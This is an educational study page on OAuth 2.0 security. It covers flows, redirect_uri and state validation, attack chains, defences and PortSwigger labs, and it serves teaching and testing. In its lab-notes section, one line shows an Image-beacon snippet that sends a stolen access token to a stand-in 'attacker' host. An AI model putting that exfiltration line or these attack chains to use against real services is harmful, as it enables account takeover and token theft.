---
{
  "domain": "b16-identity-and-access-management",
  "subject": "Protocols and tokens",
  "title": "OAuth 2.0",
  "difficulty": "intermediate",
  "importance": "core",
  "tier": "compact",
  "order": 423,
  "prerequisites": [
    "access-tokens"
  ],
  "subtopics": [],
  "alsoIn": [
    "b5-web-technologies-and-web-security",
    "b6-api-security"
  ],
  "related": [
    "authentication",
    "jwt",
    "openid-connect-security",
    "sessions",
    "open-redirects",
    "access-tokens",
    "refresh-tokens"
  ],
  "written": true,
  "depth": "deep",
  "commands": [
    "curl"
  ],
  "tools": [
    "burp-suite"
  ],
  "references": [
    {
      "title": "PortSwigger Web Security Academy: OAuth 2.0 authentication vulnerabilities",
      "url": "https://portswigger.net/web-security/oauth",
      "kind": "tutorial"
    },
    {
      "title": "RFC 6749: The OAuth 2.0 Authorization Framework",
      "url": "https://www.rfc-editor.org/rfc/rfc6749",
      "kind": "standard"
    },
    {
      "title": "OAuth 2.0 Security Best Current Practice (RFC 9700)",
      "url": "https://www.rfc-editor.org/rfc/rfc9700",
      "kind": "standard"
    },
    {
      "title": "OWASP Web Security Testing Guide: Testing OAuth",
      "url": "https://owasp.org/www-project-web-security-testing-guide/",
      "kind": "official"
    },
    {
      "title": "HackTricks: OAuth",
      "url": "https://book.hacktricks.wiki/",
      "kind": "tutorial"
    }
  ],
  "lastReviewed": "2026-12-06"
}
---
## In plain words

OAuth is the "Log in with Google / GitHub" flow. It lets an app get *limited access* to your account on another service without you handing over your password. The app is given a **token** that says "this app may do these things for this user". Most OAuth bugs are not in the crypto; they are in the *flow*: a redirect pointed at the wrong place, a step not validated, a token accepted when it should not be.

Analogy: a valet key. You give the restaurant a special key that only starts the car and opens the doors, not the boot or the glovebox. OAuth bugs are like the valet key working on *someone else's* car, or the attendant handing your key to a stranger because they did not check who was asking.

## Definition

OAuth 2.0 (RFC 6749) is an authorization framework that lets a client application obtain limited access to a resource owner's account on a resource server, via an authorization server that issues access tokens. It is widely (mis)used for authentication ("log in with X"), which is where many vulnerabilities arise.

## Why it matters

- "Log in with…" is everywhere, so OAuth bugs often mean **account takeover across many apps at once**.
- The bugs are logic/flow bugs, which automated scanners miss, making it a strong manual-testing and bug-bounty area.
- Understanding OAuth is the gateway to OpenID Connect, JWTs and modern identity, which dominate enterprise work.

## Mental model

> **OAuth is a dance between four parties with tokens passed between them. Every bug is a step where one party failed to check something it was supposed to: who the request came from, where the response is allowed to go, or whether a token really belongs to this user and this app.**

The parties: **resource owner** (you), **client** (the app), **authorization server** (Google/GitHub), **resource server** (the API). The levers attackers pull:

1. **`redirect_uri`** — where the auth server sends the user (and sometimes the token/code) back. Loose validation here is the classic bug.
2. **`state`** — the CSRF protection for the flow. Missing/unchecked `state` enables login CSRF and code injection.
3. **Token/code validation** — does the resource server check the token's audience, issuer and that the account matches?

## Core concepts

- **Flows (grant types)**: **authorization code** (with **PKCE**) is the modern, safe choice for apps; the old **implicit** flow (token in the URL fragment) is deprecated and leaky.
- **`redirect_uri`**: must be validated against a strict allowlist; partial/prefix matching and open redirects break it.
- **`state` parameter**: a random, per-request value tied to the user's session; defends the callback against CSRF.
- **Scopes**: the permissions granted; over-broad scopes increase blast radius.
- **Access vs refresh tokens**: short-lived access token for calls, longer-lived refresh token to get new ones.
- **OAuth for authn vs authz**: OAuth grants *access*; using it to prove *identity* safely needs OpenID Connect and careful validation (e.g. checking the token's audience and the user identifier).

## How it works

In the authorization-code flow: the app sends you to the auth server with its `client_id`, requested `scope`, a `redirect_uri` and a random `state`. You approve. The auth server redirects you back to the `redirect_uri` with a one-time **code** and your `state`. The app's server swaps the code (plus its client secret / PKCE verifier) for tokens, then calls the API with the access token. Security depends on: the auth server validating `redirect_uri` strictly, the app checking `state` matches, and the resource server validating the token's audience and binding it to the right account. A weakness in any of those steps is the bug.

## Deep dive

### redirect_uri is the crown jewel
If an attacker can make the auth server send the code/token to a URL they control — via loose `redirect_uri` matching, an open redirect on an allowed domain, or path/parameter tricks — they capture the victim's code and log in as them. This single parameter is behind a large share of OAuth account takeovers, which is why the spec and RFC 9700 insist on **exact-match** redirect registration.

### state is the flow's CSRF token
Without a bound, verified `state`, an attacker can stitch their own authorization response into the victim's session (login CSRF), or inject a code. Treating `state` as optional is a common, serious mistake; it must be random, tied to the session, and checked on return.

### OAuth is authorization; using it as authentication needs care
Developers often use "log in with X" to *identify* users. OAuth was designed to grant *access*, not to assert identity. Doing authentication safely means using OpenID Connect's ID token and validating its issuer, audience and the stable user identifier — otherwise bugs like accepting a token minted for a different app, or matching users by an email that another provider lets you spoof, lead to takeover.

### The implicit flow is a historical hazard
The old implicit flow returned tokens directly in the URL fragment, where they leak via history, referrer and logs. Modern guidance (RFC 9700) is authorization code + PKCE for essentially all clients. Recognising a site still using implicit flow is itself a finding worth noting.

## Worked example

On PortSwigger's OAuth labs:

1. Map the flow in Burp: identify `client_id`, `redirect_uri`, `scope`, `state`, the code, and the token exchange.
2. Test `redirect_uri` validation: does the auth server accept a modified value (different host, added path/parameters, an open redirect on an allowed domain)?
3. Test `state`: is it present, random, and checked? Remove or reuse it and see what happens.
4. For "log in with" labs, check whether the app binds the returned identity correctly, or whether a token/profile from elsewhere is accepted.
Write the exact step that failed to validate — that is the report.

## Attack scenarios

- Account takeover by capturing the victim's authorization code via a loose `redirect_uri` or an open redirect on an allowed domain.
- Login CSRF / code injection when `state` is missing or unchecked.
- Accepting tokens minted for a different client (no audience check) to impersonate users.
- Over-broad scopes granting the app (and thus an attacker who compromises it) more than needed.

## Whitebox: source to sink

The checks that must exist on the server side:

```text
Authorization server:  redirect_uri == exact registered value   (not prefix/substring)
Client (app) callback: received state == state stored for THIS session
Resource server:       token.audience == this API, token.issuer trusted, token not expired
Authn use (OIDC):      id_token validated; user matched by a stable, provider-asserted id
```

In review, find the OAuth callback handler and confirm each of these is enforced. A missing `state` check or a fuzzy `redirect_uri` match is the finding.

## Common mistakes

- **Testers**: only trying obvious `redirect_uri` hosts; missing open-redirect-assisted captures; ignoring `state`.
- **Developers**: prefix/substring `redirect_uri` matching; optional or unchecked `state`; using implicit flow; treating OAuth access as proof of identity without OIDC validation; requesting excessive scopes.

## Defences

1. **Exact-match `redirect_uri`** registration and validation.
2. **Authorization code + PKCE**; retire the implicit flow.
3. **Mandatory, bound, verified `state`** (or PKCE's equivalent protections).
4. **Validate tokens** fully on the resource server (audience, issuer, expiry); use OIDC ID tokens for authentication and validate them.
5. **Least-privilege scopes** and short-lived access tokens with rotating refresh tokens.

## Practise this (labs, in order)

1. **PortSwigger — all OAuth labs** (authentication bypass, `redirect_uri` flaws, `state` issues): https://portswigger.net/web-security/oauth
2. **PortSwigger — JWT labs** next, since OAuth tokens are often JWTs (see the JWT page): https://portswigger.net/web-security/jwt
3. **HackTricks — OAuth** for a practical checklist: https://book.hacktricks.wiki/

## Chains

- **Open redirect (low severity) + OAuth → code capture → account takeover** (the classic "chain a nothing-bug into a critical").
- **Missing `state` → login CSRF → attacker-controlled session → data access**.
- **No audience check → reuse a token from another app → impersonation**.
Drill these in the [Chaining playbook](../chaining/).

## Study real reports

- **HackerOne Hacktivity**, search **"OAuth"**, **"redirect_uri"**, **"account takeover"**: https://hackerone.com/hacktivity
- Note how often a low-severity open redirect became critical by capturing an OAuth code.

## Interview questions

1. Which OAuth flow should modern apps use, and why not implicit?
2. What does `redirect_uri` control, and why must it be exact-match?
3. What is the `state` parameter for?
4. Why is using OAuth for authentication risky without OpenID Connect?
5. How does a harmless open redirect become account takeover via OAuth?

## WEB1 lab notes: three OAuth exploitation scenarios

Three distinct OAuth weaknesses, each traced through a lab-style attack flow, cover almost everything a WEB1-style assessment checks for in an OAuth integration:

| # | Scenario | Root cause | What's actually stolen/abused |
|---|---|---|---|
| 1 | Authorization-code theft via `redirect_uri` manipulation | Weak/loose `redirect_uri` validation (substring or wildcard match instead of exact) | The authorization code, redirected to an attacker-controlled callback |
| 2 | OAuth login CSRF / account-linking CSRF | Missing or unvalidated `state` parameter | The victim's authenticated session, used to process the *attacker's own* authorization code |
| 3 | Implicit-grant token theft via stored XSS | Access token returned in the URL fragment (`response_type=token`) + a stored XSS sink elsewhere in the app | The bearer access token itself, exfiltrated by injected JavaScript |

### Scenario 1: redirect_uri manipulation → code capture

If the authorization server accepts anything that merely "looks like" the registered callback — an untrusted subdomain, a substring match, or any unregistered URI at all — an attacker crafts an authorization request pointing `redirect_uri` at a host they control. When the victim authenticates and approves, the authorization server's redirect carries the one-time authorization code straight to the attacker's page, where a few lines of JavaScript read it off `window.location.search` and exfiltrate it. Capturing the code is not automatically game over: a short-lived, single-use code bound to a specific registered `redirect_uri` and protected by PKCE forces the attacker to also hold the original `code_verifier` before they can redeem it — which is exactly why exact-match redirect validation and PKCE are described as complementary, not redundant, defences.

### Scenario 2: missing state → CSRF-driven account linking

This one is easy to misread as "the attacker steals the victim's code" — it's the opposite. The attacker authenticates as *themselves*, obtains *their own* valid authorization code, and then tricks the victim's browser (already logged into the client app) into visiting a crafted callback URL carrying that code. If the client never generated or never validates a `state` value, it has no way to tell that this authorization response wasn't the one it originally requested for this session — so it processes the attacker's code using the victim's authenticated session, potentially linking the attacker's external OAuth identity to the victim's account. The giveaway during testing is simple: does the authorization request even include a `state` parameter, and if it does, is the returned value actually checked against anything stored server-side?

### Scenario 3: implicit grant + stored XSS → bearer token theft

`response_type=token` (the implicit grant) returns the access token directly in the URL fragment rather than as an exchangeable code. The fragment never reaches the server, but it's fully readable by any JavaScript running on that page via `window.location.hash`. If the same application has an unrelated stored-XSS flaw — user-submitted content echoed back without output encoding — an attacker's stored payload runs in the victim's browser on the callback page, parses the fragment, and ships the bearer token to an attacker-controlled endpoint with an `Image` beacon (`new Image().src = "https://attacker/steal?token=" + token`, no CORS or same-origin restriction applies to a simple GET like this). The two bugs are individually survivable; combined, the fragment-exposed token and the stored XSS sink complete a full token-theft chain.

| Scenario | The one fix that closes it |
|---|---|
| redirect_uri manipulation | Exact-match registered redirect URIs; no substring/wildcard matching |
| Missing-state CSRF | Generate, session-bind, and validate a random `state` on every authorization round-trip |
| Implicit grant + XSS | Retire the implicit grant for authorization-code + PKCE; fix the output-encoding bug independently |

**Overall lesson:** none of these three bugs lives in OAuth's cryptography — each is a validation step (redirect destination, request/response binding, token exposure surface) that the spec makes optional-looking but that a secure implementation cannot actually skip.

## Revision questions

1. Name the four parties in an OAuth flow.
2. Which parameter is the flow's CSRF protection?
3. Which grant type is recommended today?
4. What three things must a resource server validate on a token?
5. Why is `redirect_uri` the most attacked parameter?
